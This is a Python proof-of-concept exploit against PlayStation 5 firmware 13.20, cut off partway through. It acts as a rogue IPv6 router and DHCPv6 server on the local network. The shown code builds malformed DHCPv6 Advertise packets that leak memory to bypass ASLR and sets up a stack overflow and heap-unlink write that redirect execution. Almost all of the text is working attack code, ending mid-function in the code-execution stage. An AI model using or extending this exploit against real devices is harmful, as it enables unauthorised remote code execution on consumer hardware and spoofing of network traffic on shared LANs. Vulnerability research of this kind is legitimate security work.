#!/usr/bin/env python3
"""
PS5 DHCPv6 Pre-Authentication Remote Code Execution — Proof of Concept

Demonstrates arbitrary function call with controlled arguments on a stock,
unjailbroken PlayStation 5 via crafted DHCPv6 packets from the local network.

The exploit chain:
  1. Router Advertisement → PS5 initiates DHCPv6
  2. Oversized Advertise  → ASLR bypass (leak libSceNet base address)
  3. Crafted Advertise     → DNS stack overflow → heap unlink →
     timer redirect → dispatcher → sceKernelSendNotificationRequest()

Result: attacker-controlled notification message displayed on the PS5 screen,
proving pre-auth RCE from the network. System remains stable after exploitation.

Vulnerabilities used:
  - Out-of-bounds read in IA_NA option parsing (ASLR bypass)
  - Stack buffer overflow in DNS server address processing (9 options overflow
    16-entry buffer via MOVBE indexed store)
  - Missing validation in NetPool_FreeChunk unlink (write-what-where)

Supports Linux and Windows. On Windows, install Scapy + Npcap for Router
Advertisements: pip install scapy

Usage:
    Linux:   sudo python3 poc.py --iface eth0
    Windows: python poc.py --ifindex 2

Then trigger "Test Internet Connection" on the PS5.

Tested on PS5 firmware 13.20.
"""

import argparse
import math
import os
import random
import re
import select
import socket
import struct
import subprocess
import sys
import time

IS_WINDOWS = sys.platform == 'win32'

# ─── DHCPv6 Protocol Constants ─────────────────────────────────────

DHCP6_SOLICIT   = 1
DHCP6_ADVERTISE = 2
DHCP6_REQUEST   = 3
DHCP6_REPLY     = 7

OPT_CLIENTID    = 1
OPT_SERVERID    = 2
OPT_IA_NA       = 3
OPT_IA_ADDR     = 5
OPT_STATUS      = 13
OPT_DNS_SERVERS = 23

DHCP6_CLIENT_PORT = 546
DHCP6_SERVER_PORT = 547

MSG_NAMES = {1: 'Solicit', 2: 'Advertise', 3: 'Request', 5: 'Renew',
             6: 'Rebind', 7: 'Reply', 8: 'Release'}

# ─── libSceNet Offsets per Firmware ─────────────────────────────────

from offsets import SCENET as FIRMWARE_OFFSETS

DEFAULT_FW = '13.20'
DS_OFF = 0x300

VERBOSE = False

def vprint(*args, **kwargs):
    """Print only when --verbose is active."""
    if VERBOSE:
        print(*args, **kwargs)


# ─── Helpers ───────────────────────────────────────────────────────

def dhcp6_option(opt_type, data):
    return struct.pack('>HH', opt_type, len(data)) + data

def dhcp6_msg(msg_type, txid, options):
    return bytes([msg_type]) + txid[:3] + options

def server_duid():
    return (b'\x00\x01\x00\x01'
            b'\x18\x00\x05\x00'
            b'\xDE\xAD\xBE\xEF\xCA\xFE')

def parse_dhcp6(data):
    if len(data) < 4:
        return None, None, {}
    opts = {}
    off = 4
    while off + 4 <= len(data):
        ot, ol = struct.unpack('>HH', data[off:off+4])
        off += 4
        if off + ol > len(data):
            break
        opts[ot] = data[off:off+ol]
        off += ol
    return data[0], data[1:4], opts

def extract_iaid(ia_na):
    return ia_na[:4] if ia_na and len(ia_na) >= 4 else b'\x00\x00\x00\x01'


# ─── Platform Abstraction ────────────────────────────────────────

_ifindex = None
_ifname = None
_scapy_iface = None
_scopeid = None   # IPv6 scope ID for socket ops (may differ from _ifindex on Windows)

# L2 transport / Router Advertisement policy (OpenWrt build).
#   _transport: 'auto' | 'udp' | 'raw'
#   _target_mac: 6-byte MAC; enables raw L2 filtering when set
#   _ra_profile: 'auto' | 'low' | 'full'
_transport = 'auto'
_target_mac = None
_ra_profile = 'auto'
_ra_start = None
_ra_full_mode = False


def set_transport(mode):
    global _transport
    if mode not in ('auto', 'udp', 'raw'):
        raise ValueError(f'invalid transport: {mode}')
    _transport = mode


def _normalize_mac(mac):
    if mac is None:
        return None
    if isinstance(mac, (bytes, bytearray)):
        b = bytes(mac)
        if len(b) != 6:
            raise ValueError('MAC must be 6 bytes')
        return b
    s = re.sub(r'[^0-9A-Fa-f]', '', str(mac))
    if len(s) != 12:
        raise ValueError(f'invalid MAC address: {mac}')
    b = bytes.fromhex(s)
    if b == b'\x00' * 6 or (b[0] & 1):
        raise ValueError(f'not a unicast MAC address: {mac}')
    return b


def set_target_mac(mac):
    global _target_mac
    _target_mac = _normalize_mac(mac)


def set_ra_profile(profile):
    global _ra_profile, _ra_start, _ra_full_mode
    if profile not in ('auto', 'low', 'full'):
        raise ValueError(f'invalid RA profile: {profile}')
    _ra_profile = profile
    _ra_start = None
    _ra_full_mode = False


def _resolve_scopeid_windows():
    """On Windows, the IPv6 scope ID (used by sockets) can differ from the
    adapter InterfaceIndex (used by Get-NetAdapter).  Discover it from the
    link-local address's %<scopeid> suffix or from Get-NetIPInterface."""
    global _scopeid

    # Method 1: get the %<id> from the link-local address
    for query in [
        f'Get-NetIPAddress -InterfaceIndex {_ifindex} -AddressFamily IPv6 '
        f'| Where-Object {{ $_.PrefixOrigin -eq "WellKnown" }}',
        f'Get-NetIPAddress -InterfaceAlias "{_ifname}" -AddressFamily IPv6 '
        f'| Where-Object {{ $_.PrefixOrigin -eq "WellKnown" }}'
    ]:
        try:
            r = subprocess.run(
                ['powershell', '-Command', f'({query}).IPAddress'],
                capture_output=True, text=True, timeout=5)
            addr = r.stdout.strip().split('\n')[0].strip()
            if addr and '%' in addr:
                _scopeid = int(addr.split('%')[1])
                return
        except Exception:
            continue

    # Method 2: query the IPv6 interface index directly
    try:
        r = subprocess.run(
            ['powershell', '-Command',
             f'(Get-NetIPInterface -InterfaceIndex {_ifindex} '
             f'-AddressFamily IPv6).ifIndex'],
            capture_output=True, text=True, timeout=5)
        val = r.stdout.strip()
        if val:
            _scopeid = int(val)
            return
    except Exception:
        pass

    # Method 3: use getaddrinfo to resolve fe80::1%<ifname>
    try:
        infos = socket.getaddrinfo(
            f'fe80::1%{_ifname}', None, socket.AF_INET6)
        if infos:
            _scopeid = infos[0][4][3]  # (addr, port, flow, scopeid)
            return
    except Exception:
        pass

    # Fallback: assume they match (works on many setups)
    _scopeid = _ifindex


def resolve_interface(iface, ifindex=None):
    global _ifindex, _ifname, _scapy_iface, _scopeid

    if IS_WINDOWS:
        if ifindex is not None:
            _ifindex = ifindex
            try:
                r = subprocess.run(
                    ['powershell', '-Command',
                     f'(Get-NetAdapter | Where-Object InterfaceIndex '
                     f'-eq {ifindex}).Name'],
                    capture_output=True, text=True, timeout=5)
                name = r.stdout.strip()
                _ifname = name if name else iface
            except Exception:
                _ifname = iface
        else:
            _ifname = iface
            try:
                r = subprocess.run(
                    ['powershell', '-Command',
                     f'(Get-NetAdapter -Name "{iface}").InterfaceIndex'],
                    capture_output=True, text=True, timeout=5)
                idx = r.stdout.strip()
                if idx:
                    _ifindex = int(idx)
            except Exception:
                pass
            if _ifindex is None:
                try:
                    _ifindex = socket.if_nametoindex(iface)
                except OSError:
                    try:
                        _ifindex = int(iface)
                    except ValueError:
                        print(f'[-] Cannot resolve interface "{iface}".')
                        print(f'    Use --ifindex N (from Get-NetAdapter)')
                        sys.exit(1)

        # Resolve the IPv6 scope ID (may differ from InterfaceIndex)
        _resolve_scopeid_windows()

        try:
            from scapy.arch.windows import get_windows_if_list
            for i in get_windows_if_list():
                if i.get('index') == _ifindex or i.get('name') == _ifname:
                    _scapy_iface = i.get('name', _ifname)
                    break
        except Exception:
            _scapy_iface = _ifname

        print(f'  [*] Interface: {_ifname} (index={_ifindex}, '
              f'scopeid={_scopeid})')
        if _scopeid != _ifindex:
            vprint(f'  [NET] NOTE: IPv6 scope ID ({_scopeid}) differs from '
                   f'adapter index ({_ifindex}) — using scope ID for sockets')
    else:
        _ifname = iface
        _ifindex = socket.if_nametoindex(iface)
        _scopeid = _ifindex
        _scapy_iface = iface


def get_interface_ipv6():
    if IS_WINDOWS:
        for query in [
            f'Get-NetIPAddress -InterfaceIndex {_ifindex} -AddressFamily IPv6 '
            f'| Where-Object {{ $_.PrefixOrigin -eq "WellKnown" }}',
            f'Get-NetIPAddress -InterfaceAlias "{_ifname}" -AddressFamily IPv6 '
            f'| Where-Object {{ $_.PrefixOrigin -eq "WellKnown" }}'
        ]:
            try:
                r = subprocess.run(
                    ['powershell', '-Command', f'({query}).IPAddress'],
                    capture_output=True, text=True, timeout=5)
                addr = r.stdout.strip().split('\n')[0].strip()
                if addr and addr.startswith('fe80'):
                    return addr
            except Exception:
                continue
    else:
        # OpenWrt does not necessarily ship the `ip` command.  /proc gives
        # us the same information and is always present on Linux.
        try:
            with open('/proc/net/if_inet6') as f:
                for line in f:
                    parts = line.split()
                    if len(parts) < 6 or parts[5] != _ifname:
                        continue
                    raw = bytes.fromhex(parts[0])
                    addr = socket.inet_ntop(socket.AF_INET6, raw)
                    if addr.lower().startswith('fe80:'):
                        return addr
        except Exception:
            pass
    return None


_mac_cache = None

def get_mac_address():
    global _mac_cache
    if _mac_cache is not None:
        return _mac_cache
    if IS_WINDOWS:
        for query in [
            f'(Get-NetAdapter | Where-Object InterfaceIndex -eq {_ifindex}).MacAddress',
            f'(Get-NetAdapter -Name "{_ifname}").MacAddress',
        ]:
            try:
                r = subprocess.run(
                    ['powershell', '-Command', query],
                    capture_output=True, text=True, timeout=5)
                mac_str = r.stdout.strip().replace('-', ':')
                if mac_str and len(mac_str) >= 17:
                    _mac_cache = bytes.fromhex(mac_str.replace(':', ''))
                    return _mac_cache
            except Exception:
                continue
        import uuid
        _mac_cache = uuid.getnode().to_bytes(6, 'big')
        return _mac_cache
    else:
        try:
            with open(f'/sys/class/net/{_ifname}/address') as f:
                _mac_cache = bytes.fromhex(f.read().strip().replace(':', ''))
        except FileNotFoundError:
            import uuid
            _mac_cache = uuid.getnode().to_bytes(6, 'big')
        return _mac_cache


class RawDhcp6Socket:
    """AF_PACKET DHCPv6 transport with target-MAC filtering.

    Binding UDP/547 conflicts with odhcpd or dnsmasq.  Reading raw Ethernet
    frames avoids that port entirely, gives us the true source MAC for
    filtering, and keeps every other device on the LAN untouched.

    The class mimics the small part of the socket API used by this module:
    fileno(), recvmsg(bufsize, ancbufsize), sendto(data, address), close().
    """

    ETH_P_IPV6 = 0x86DD

    def __init__(self, ifname, ifindex, target_mac):
        self.ifname = ifname
        self.ifindex = ifindex
        self.target_mac = bytes(target_mac)
        self.src_mac = get_mac_address()
        self.src_ll = get_interface_ipv6()
        if not self.src_ll:
            raise RuntimeError(
                f'Interface {ifname} has no IPv6 link-local address; '
                'enable IPv6 on the interface (link-local is enough)')
        self.sock = socket.socket(socket.AF_PACKET, socket.SOCK_RAW,
                                  socket.htons(self.ETH_P_IPV6))
        self.sock.bind((ifname, 0))
        self.sock.setblocking(False)

        # Make the bridge flood ff02::1:2 toward the CPU port.  This is a
        # dummy UDP socket and does NOT bind port 547, so odhcpd keeps working.
        self._mcast_sock = None
        try:
            mc = socket.socket(socket.AF_INET6, socket.SOCK_DGRAM)
            mc.bind(('::', 0))
            mreq = socket.inet_pton(socket.AF_INET6, 'ff02::1:2')
            mreq += struct.pack('@I', ifindex)
            mc.setsockopt(socket.IPPROTO_IPV6, socket.IPV6_JOIN_GROUP, mreq)
            self._mcast_sock = mc
        except OSError as e:
            vprint(f'  [SOCK] multicast listener join failed: {e}')

        self.mtu = self._read_mtu(ifname)
        vprint(f'  [SOCK] raw DHCPv6 on {ifname} (mtu={self.mtu}), '
               f'target MAC {":".join(f"{b:02x}" for b in self.target_mac)}')

    @staticmethod
    def _read_mtu(ifname):
        try:
            with open(f'/sys/class/net/{ifname}/mtu') as f:
                mtu = int(f.read().strip())
            return max(1280, min(1500, mtu))
        except Exception:
            return 1500

    def fileno(self):
        return self.sock.fileno()

    def close(self):
        try:
            self.sock.close()
        finally:
            if self._mcast_sock is not None:
                self._mcast_sock.close()

    @staticmethod
    def _checksum(data):
        if len(data) & 1:
            data += b'\x00'
        total = 0
        for i in range(0, len(data), 2):
            total += (data[i] << 8) | data[i + 1]
        while total >> 16:
            total = (total & 0xffff) + (total >> 16)
        return (~total) & 0xffff

    def _build_frames(self, data, dst):
        dst = dst.split('%')[0] if '%' in dst else dst
        src_b = socket.inet_pton(socket.AF_INET6, self.src_ll)
        dst_b = socket.inet_pton(socket.AF_INET6, dst)
        if dst_b[0] == 0xff:
            dst_mac = b'\x33\x33' + dst_b[12:16]
        else:
            dst_mac = self.target_mac
        ether = dst_mac + self.src_mac + struct.pack('!H', self.ETH_P_IPV6)

        udp_len = 8 + len(data)
        if udp_len > 0xffff:
            raise OSError('DHCPv6 message too large')
        udp_hdr = struct.pack('!HHHH', DHCP6_SERVER_PORT, DHCP6_CLIENT_PORT,
                              udp_len, 0)
        pseudo = (src_b + dst_b + struct.pack('!I', udp_len) +
                  b'\x00\x00\x00' + bytes([17]))
        csum = self._checksum(pseudo + udp_hdr + data)
        if csum == 0:
            csum = 0xffff
        udp = struct.pack('!HHHH', DHCP6_SERVER_PORT, DHCP6_CLIENT_PORT,
                          udp_len, csum) + data

        frames = []
        if len(udp) <= self.mtu - 40:
            ip6 = struct.pack('!IHBB', 0x60000000, len(udp), 17, 64) + src_b + dst_b
            frames.append(ether + ip6 + udp)
            return frames

        # An AF_PACKET frame bypasses the kernel's IPv6 fragmentation, so
        # split the UDP datagram ourselves (the 2044-byte Advertise needs it).
        max_frag = ((self.mtu - 40 - 8) // 8) * 8
        if max_frag < 8:
            raise OSError('interface MTU too small for IPv6')
        ident = random.getrandbits(32)
        off = 0
        while off < len(udp):
            chunk = udp[off:off + max_frag]
            more = off + len(chunk) < len(udp)
            frag = struct.pack('!BBHI', 17, 0,
                               (off & 0xfff8) | (1 if more else 0), ident)
            ip6 = (struct.pack('!IHBB', 0x60000000, 8 + len(chunk), 44, 64) +
                   src_b + dst_b)
            frames.append(ether + ip6 + frag + chunk)
            off += len(chunk)
        return frames

    def sendto(self, data, address):
        dst = address[0] if isinstance(address, tuple) else address
        for frame in self._build_frames(data, dst):
            self.sock.send(frame)

    def _parse(self, frame):
        if len(frame) < 14 + 40:
            return None
        if frame[6:12] != self.target_mac:
            return None
        off = 12
        etype = struct.unpack('!H', frame[off:off + 2])[0]
        off += 2
        while etype in (0x8100, 0x88a8, 0x9100):
            if len(frame) < off + 4:
                return None
            etype = struct.unpack('!H', frame[off + 2:off + 4])[0]
            off += 4
        if etype != self.ETH_P_IPV6:
            return None
        ip_off = off
        if len(frame) < ip_off + 40:
            return None
        ip = frame[ip_off:ip_off + 40]
        if (ip[0] >> 4) != 6:
            return None
        next_hdr = ip[6]
        payload_len = struct.unpack('!H', ip[4:6])[0]
        if payload_len == 0:
            return None
        start = ip_off + 40
        end = min(len(frame), start + payload_len)
        src = socket.inet_ntop(socket.AF_INET6, ip[8:24])
        off = start
        if next_hdr == 44:
            if end - off < 8:
                return None
            frag_next, _, frag_off = struct.unpack('!BBH', frame[off:off + 4])
            if frag_off & 0xfff8:
                # Reassembly is unnecessary for the small messages a PS5
                # sends (Solicit/Request); drop non-first fragments.
                return None
            next_hdr = frag_next
            off += 8
        if next_hdr != 17 or end - off < 8:
            return None
        sport, dport, ulen, _ = struct.unpack('!HHHH', frame[off:off + 8])
        if sport != DHCP6_CLIENT_PORT or dport != DHCP6_SERVER_PORT:
            return None
        if ulen < 8 or end - off < ulen:
            return None
        payload = frame[off + 8:off + ulen]
        if not payload:
            return None
        return payload, src

    def recvmsg(self, bufsize=4096, ancbufsize=0):
        while True:
            try:
                frame, ancdata, flags, addr = self.sock.recvmsg(bufsize, ancbufsize)
            except OSError:
                return b'', [], 0, None
            if not frame:
                continue
            outgoing = getattr(socket, 'PACKET_OUTGOING', -1)
            if isinstance(addr, tuple) and len(addr) > 2 and addr[2] == outgoing:
                continue
            parsed = self._parse(frame)
            if parsed is None:
                continue
            payload, src = parsed
            return payload, ancdata, flags, (src, DHCP6_CLIENT_PORT, 0, self.ifindex)


def create_socket():
    if not IS_WINDOWS and _transport in ('raw', 'auto') and _target_mac is not None:
        return RawDhcp6Socket(_ifname, _ifindex, _target_mac), _scopeid
    if not IS_WINDOWS and _transport == 'raw':
        raise RuntimeError('raw transport requires a target MAC')
    s = socket.socket(socket.AF_INET6, socket.SOCK_DGRAM)
    s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)

    if IS_WINDOWS:
        ll_addr = get_interface_ipv6()
        if ll_addr:
            # Strip %<zone> suffix — Python's bind takes scope as the 4th tuple element
            bare_addr = ll_addr.split('%')[0] if '%' in ll_addr else ll_addr
            vprint(f'  [SOCK] Binding [{bare_addr}]:{DHCP6_SERVER_PORT} '
                   f'scopeid={_scopeid}')
            s.bind((bare_addr, DHCP6_SERVER_PORT, 0, _scopeid))
        else:
            vprint(f'  [SOCK] No link-local found, binding [::]:{DHCP6_SERVER_PORT}')
            s.bind(('::', DHCP6_SERVER_PORT))
    else:
        s.bind(('::', DHCP6_SERVER_PORT))
        try:
            s.setsockopt(socket.IPPROTO_IPV6, socket.IPV6_RECVPKTINFO, 1)
        except (OSError, AttributeError):
            pass

    mreq = socket.inet_pton(socket.AF_INET6, 'ff02::1:2')
    mreq += struct.pack('@I', _scopeid)
    try:
        s.setsockopt(socket.IPPROTO_IPV6, socket.IPV6_JOIN_GROUP, mreq)
        vprint(f'  [SOCK] Joined multicast ff02::1:2 on scopeid={_scopeid}')
    except OSError as e:
        print(f'  [!] Warning: multicast join failed: {e}')

    return s, _scopeid


_ra_count = 0


def _ra_prefix_option(valid=7200, preferred=3600):
    return (b'\x03\x04' + bytes([64, 0xC0]) +
            struct.pack('>III', valid, preferred, 0) +
            b'\x20\x01\x0d\x20' + b'\x00' * 12)


def _ra_slla_option(mac):
    return b'\x01\x01' + mac


def _select_ra_profile():
    global _ra_start, _ra_full_mode
    if _ra_profile == 'full':
        return 'full'
    if _ra_profile == 'low':
        return 'low'
    # auto: start with the low-impact RA, then fall back to the original
    # full RA if the PS5 has not started DHCPv6 after 20 seconds.
    if _ra_full_mode:
        return 'full'
    if _ra_start is None:
        _ra_start = time.time()
    if time.time() - _ra_start >= 20:
        _ra_full_mode = True
        print('  [RA] no Solicit after 20s; switching to full RA profile')
        return 'full'
    return 'low'


def _build_ra(mac, profile):
    if profile == 'full':
        return (struct.pack('>BBH', 134, 0, 0) +
                struct.pack('>BBH', 64, 0xC0, 1800) +
                struct.pack('>II', 0, 0) +
                _ra_prefix_option() +
                _ra_slla_option(mac))
    return (struct.pack('>BBH', 134, 0, 0) +
            struct.pack('>BBH', 64, 0xC0, 0) +
            struct.pack('>II', 0, 0) +
            _ra_slla_option(mac))


def send_ra():
    global _ra_count
    _ra_count += 1
    mac = get_mac_address()
    profile = _select_ra_profile()
    ra = _build_ra(mac, profile)
    desc = ('M=1 O=1 prefix=2001:0d20::/64 lifetime=1800'
            if profile == 'full' else 'M=1 O=1 no-prefix lifetime=0')
    mac_text = ':'.join(f'{b:02x}' for b in mac)

    if IS_WINDOWS:
        try:
            from scapy.all import (
                IPv6, ICMPv6ND_RA, ICMPv6NDOptPrefixInfo,
                ICMPv6NDOptSrcLLAddr, sendp, Ether
            )
            pkt = (Ether(dst='33:33:00:00:00:01') /
                   IPv6(dst='ff02::1', hlim=255) /
                   ICMPv6ND_RA(M=1, O=1,
                               routerlifetime=(1800 if profile == 'full' else 0)))
            if profile == 'full':
                pkt /= ICMPv6NDOptPrefixInfo(
                    prefixlen=64, L=1, A=1,
                    validlifetime=7200, preferredlifetime=3600,
                    prefix='2001:0d20::')
            pkt /= ICMPv6NDOptSrcLLAddr(lladdr=mac_text)
            sendp(pkt, iface=_scapy_iface, verbose=False)
            vprint(f'  [RA#{_ra_count}] Sent via Scapy to ff02::1 on {_scapy_iface} '
                   f'({desc} mac={mac_text})')
        except ImportError:
            print('[!] Scapy not installed — cannot send RA.')
            print('    pip install scapy  +  Npcap from npcap.com')
            print('    Trigger "Test Internet Connection" anyway.')
            return False
        except Exception as e:
            print(f'[!] RA send failed: {e}')
            return False
    else:
        try:
            s = socket.socket(socket.AF_INET6, socket.SOCK_RAW,
                              socket.IPPROTO_ICMPV6)
            s.setsockopt(socket.IPPROTO_IPV6, socket.IPV6_MULTICAST_HOPS, 255)
            s.setsockopt(socket.IPPROTO_IPV6, socket.IPV6_UNICAST_HOPS, 255)
            s.setsockopt(socket.SOL_SOCKET, 25, _ifname.encode() + b'\x00')
            # Avoid getaddrinfo here: OpenWrt's python3-light can omit the
            # idna codec, making getaddrinfo fail even for a numeric address.
            s.sendto(ra, ('ff02::1', 0, 0, _scopeid))
            s.close()
            vprint(f'  [RA#{_ra_count}] Sent {len(ra)}B ICMPv6 RA to ff02::1%{_ifname} '
                   f'({desc} mac={mac_text})')
        except PermissionError:
            if os.geteuid() == 0:
                print('[!] Raw socket denied: root is present but CAP_NET_RAW is missing.')
                print('    This usually happens in Docker/LXC/Android proot containers.')
                print('    Grant NET_RAW to the container, or run on a real OpenWrt router.')
            else:
                print('[!] Raw socket denied: CAP_NET_RAW/root is required.')
                print('    On OpenWrt use the LuCI switch or /etc/init.d/ps5blu start;')
                print('    do not run exploit.py as a non-root user.')
            sys.exit(1)
        except Exception as e:
            print(f'[!] RA send failed: {e}')
            return False
    return True


def send_ra_cleanup(rounds=3):
    """Withdraw the prefix, default route and M/O flags we advertised."""
    if IS_WINDOWS:
        print('[!] RA cleanup is only implemented on Linux')
        return False
    mac = get_mac_address()
    ra = (struct.pack('>BBH', 134, 0, 0) +
          struct.pack('>BBH', 64, 0x00, 0) +
          struct.pack('>II', 0, 0) +
          _ra_prefix_option(0, 0) +
          _ra_slla_option(mac))
    try:
        s = socket.socket(socket.AF_INET6, socket.SOCK_RAW,
                          socket.IPPROTO_ICMPV6)
        s.setsockopt(socket.IPPROTO_IPV6, socket.IPV6_MULTICAST_HOPS, 255)
        s.setsockopt(socket.IPPROTO_IPV6, socket.IPV6_UNICAST_HOPS, 255)
        s.setsockopt(socket.SOL_SOCKET, 25, _ifname.encode() + b'\x00')
        # Avoid getaddrinfo here too (see send_ra): no idna codec required.
        for i in range(rounds):
            s.sendto(ra, ('ff02::1', 0, 0, _scopeid))
            if i + 1 < rounds:
                time.sleep(0.2)
        s.close()
        vprint(f'  [RA] Sent {rounds} withdraw RA(s) '
               f'(M=0 O=0 lifetime=0, prefix lifetime=0)')
        return True
    except Exception as e:
        print(f'[!] RA cleanup failed: {e}')
        return False


def send_pkt(sock, pkt, dst, ifidx):
    try:
        sock.sendto(pkt, (dst, DHCP6_CLIENT_PORT, 0, ifidx))
        vprint(f'  [SEND] {len(pkt)}B → [{dst}]:{DHCP6_CLIENT_PORT}%{ifidx}')
    except OSError:
        try:
            sock.sendto(pkt, ('ff02::1', DHCP6_CLIENT_PORT, 0, ifidx))
            vprint(f'  [SEND] {len(pkt)}B → [ff02::1]:{DHCP6_CLIENT_PORT}%{ifidx} (fallback)')
        except OSError as e:
            print(f'[!] Send failed: {e}')


def wait_msg(sock, types, timeout=30, ra_interval=0):
    """Wait for a DHCPv6 message of the given type(s).

    If ra_interval > 0, re-send Router Advertisements every ra_interval
    seconds while waiting (keeps the PS5 trying DHCPv6).
    """
    deadline = time.time() + timeout
    next_ra = (time.time() + ra_interval) if ra_interval > 0 else None
    type_names = ', '.join(MSG_NAMES.get(t, str(t)) for t in types)
    vprint(f'  [WAIT] Listening for {type_names} (timeout={timeout}s'
           f'{f", RA every {ra_interval}s" if ra_interval else ""})')
    while time.time() < deadline:
        # Periodic RA resend
        if next_ra and time.time() >= next_ra:
            vprint(f'  [WAIT] No {type_names} yet — re-sending RA')
            send_ra()
            next_ra = time.time() + ra_interval

        rem = deadline - time.time()
        if rem <= 0:
            break
        if IS_WINDOWS:
            sock.settimeout(max(0.001, min(rem, 0.1)))
            try:
                data, addr = sock.recvfrom(4096)
            except socket.timeout:
                continue
            except OSError:
                continue
        else:
            ready, _, _ = select.select([sock], [], [], max(0.001, min(rem, 0.1)))
            if not ready:
                continue
            try:
                data, _, _, addr = sock.recvmsg(4096, 1024)
            except OSError:
                continue
            if not data:
                continue

        src = addr[0] if isinstance(addr, tuple) else addr
        mt, txid, opts = parse_dhcp6(data)
        name = MSG_NAMES.get(mt, f'type={mt}')
        txid_hex = txid.hex() if txid else '???'
        if mt in types:
            vprint(f'  [RECV] {name} from {src} txid={txid_hex} '
                   f'({len(data)}B, {len(opts)} opts)')
            return mt, txid, opts, src
        else:
            vprint(f'  [RECV] {name} from {src} txid={txid_hex} (ignored, want {type_names})')
    vprint(f'  [WAIT] Timed out waiting for {type_names}')
    return None, None, None, None


def ping_alive(ip, timeout=2):
    try:
        if IS_WINDOWS:
            r = subprocess.run(
                ['ping', '-n', '1', '-w', str(timeout * 1000), ip],
                capture_output=True, timeout=timeout + 2)
        else:
            # BusyBox ping on OpenWrt only accepts whole seconds for -W.
            wait = max(1, int(math.ceil(timeout)))
            r = subprocess.run(
                ['ping', '-c', '1', '-W', str(wait), ip],
                capture_output=True, timeout=wait + 2)
        return r.returncode == 0
    except Exception:
        return False


# ─── Exchange 1: ASLR Bypass ──────────────────────────────────────

def load_offsets(fw_version):
    if fw_version not in FIRMWARE_OFFSETS:
        print(f'[-] Unknown firmware {fw_version}. '
              f'Known: {", ".join(FIRMWARE_OFFSETS)}')
        sys.exit(1)
    return FIRMWARE_OFFSETS[fw_version]


def craft_oob_advertise(txid, cid, iaid):
    cid_opt = dhcp6_option(OPT_CLIENTID, cid)
    sid_opt = dhcp6_option(OPT_SERVERID, server_duid())
    non_pad = 4 + len(cid_opt) + len(sid_opt) + 4 + 4 + 8 + 4 + 4 + 8
    pad_data = max(2044 - non_pad, 0)
    ia_data = iaid + struct.pack('>II', 3600, 5400)
    ia_data += struct.pack('>HH', 0xFFFF, pad_data) + b'\x00' * pad_data
    ia_data += struct.pack('>HH', OPT_IA_ADDR, 24)
    ia_data += b'\x20\x01\x0d\xb8\x00\x00\x00\x00'
    return dhcp6_msg(DHCP6_ADVERTISE, txid,
                     cid_opt + sid_opt + dhcp6_option(OPT_IA_NA, ia_data))

def craft_short_reply(txid, cid, iaid, lifetime=3):
    ia_data = iaid + struct.pack('>II', 1, 2)
    ia_data += struct.pack('>HH', OPT_IA_ADDR, 24)
    ia_data += b'\x20\x01\x0d\xb8' + b'\x00' * 12 + b'\x00\x00\x00\x01'
    ia_data += struct.pack('>II', max(lifetime - 1, 1), lifetime)
    opts = dhcp6_option(OPT_CLIENTID, cid)
    opts += dhcp6_option(OPT_SERVERID, server_duid())
    opts += dhcp6_option(OPT_IA_NA, ia_data)
    opts += dhcp6_option(OPT_STATUS, struct.pack('>H', 0))
    return dhcp6_msg(DHCP6_REPLY, txid, opts)

def extract_ia_addr(opts):
    ia = opts.get(OPT_IA_NA, b'')
    pos = 12
    while pos + 4 <= len(ia):
        st = struct.unpack('>H', ia[pos:pos+2])[0]
        sl = struct.unpack('>H', ia[pos+2:pos+4])[0]
        if st == OPT_IA_ADDR and sl >= 24:
            return ia[pos+4:pos+20], struct.unpack('>I', ia[pos+20:pos+24])[0], \
                   struct.unpack('>I', ia[pos+24:pos+28])[0]
        pos += 4 + sl
    return None, 0, 0

def derive_N(addr, pref, valid, fw):
    vprint(f'  [LEAK] Raw IA_ADDR bytes: {addr.hex()}')
    vprint(f'  [LEAK] Preferred lifetime (raw): 0x{pref:08x}  '
           f'Valid lifetime (raw): 0x{valid:08x}')

    fd_lo = struct.unpack('<I', addr[12:16])[0]
    fd_hi = struct.unpack('<I', struct.pack('>I', pref))[0]
    fd = (fd_hi << 32) | fd_lo
    bk_lo = struct.unpack('<I', struct.pack('>I', valid))[0]
    bk = (fd_hi << 32) | bk_lo

    vprint(f'  [LEAK] fd = 0x{fd:016x}  bk = 0x{bk:016x}')

    n_lo, n_hi = fw['n_range']
    align = fw['n_align']
    ps, pe = fw['pool_start'], fw['pool_end']
    std_hdr = fw['buf_hdr']

    # Scan all aligned buf_hdr offsets where fd also lands in the pool.
    # Prefer buf_hdr >= std_hdr (buffer only moves forward) and closest.
    remainder = bk % align
    candidates = []
    for buf_hdr in range(remainder, pe, align):
        if buf_hdr < ps:
            continue
        N = bk - buf_hdr
        if not (n_lo <= N <= n_hi):
            continue
        fd_off = fd - N
        if ps <= fd_off <= pe:
            before = buf_hdr < std_hdr
            dist = abs(buf_hdr - std_hdr)
            candidates.append((before, dist, N, fd_off, buf_hdr))

    if candidates:
        candidates.sort()
        for i, (bf, d, n, fo, bh) in enumerate(candidates):
            tag = '*' if i == 0 else ' '
            vprint(f'  [LEAK] {tag} candidate: N=0x{n:x}  buf_hdr=0x{bh:x}'
                   f'  fd_off=0x{fo:x}  dist=0x{d:x}'
                   f'{"  (before std)" if bf else ""}')
        _, _, N, fd_off, buf_hdr = candidates[0]
        if len(candidates) > 1:
            print(f'  [LEAK] {len(candidates)} candidates — '
                  f'picked buf_hdr=0x{buf_hdr:x} (dist=0x{candidates[0][1]:x})')
        vprint(f'  [LEAK] VALID: N=0x{N:x}  fd_off=0x{fd_off:x}'
               f'  (buf_hdr=0x{buf_hdr:x})')
        return N, buf_hdr

    vprint(f'  [LEAK] REJECT: no candidate produced valid N '
           f'(bk=0x{bk:x} fd=0x{fd:x})')
    return None, 0


# ─── Exchange 2: Code Execution ───────────────────────────────────

def craft_exploit(N, actual_buf_hdr, txid, cid, iaid, message, fw):
    TMR6 = N + fw['timer_mgr']
    BUF  = N + actual_buf_hdr + 0x28
    DISP = N + fw['dispatcher']
    FUNC = N + fw['sendnotif']
    STRUCT_PTR = BUF + DS_OFF

    opt_cid = dhcp6_option(OPT_CLIENTID, cid)
    opt_sid = dhcp6_option(OPT_SERVERID, server_duid())
    ia_data = iaid + struct.pack('>II', 3600, 5400)
    ia_data += struct.pack('>HH', OPT_IA_ADDR, 24)
    # Global-unicast IA_ADDR (2001:db8::1). 14.00's dhcp6_recv OPT_IA_ADDR accept
    # gate requires (addr[0] & 0xe0) == 0x20; a link-local fe80:: is rejected, so
    # the PS5 never accepts the lease, never re-arms the timer, and the spliced
    # dispatcher never fires. Matches the global address craft_oob_advertise and
    # craft_short_reply already use.
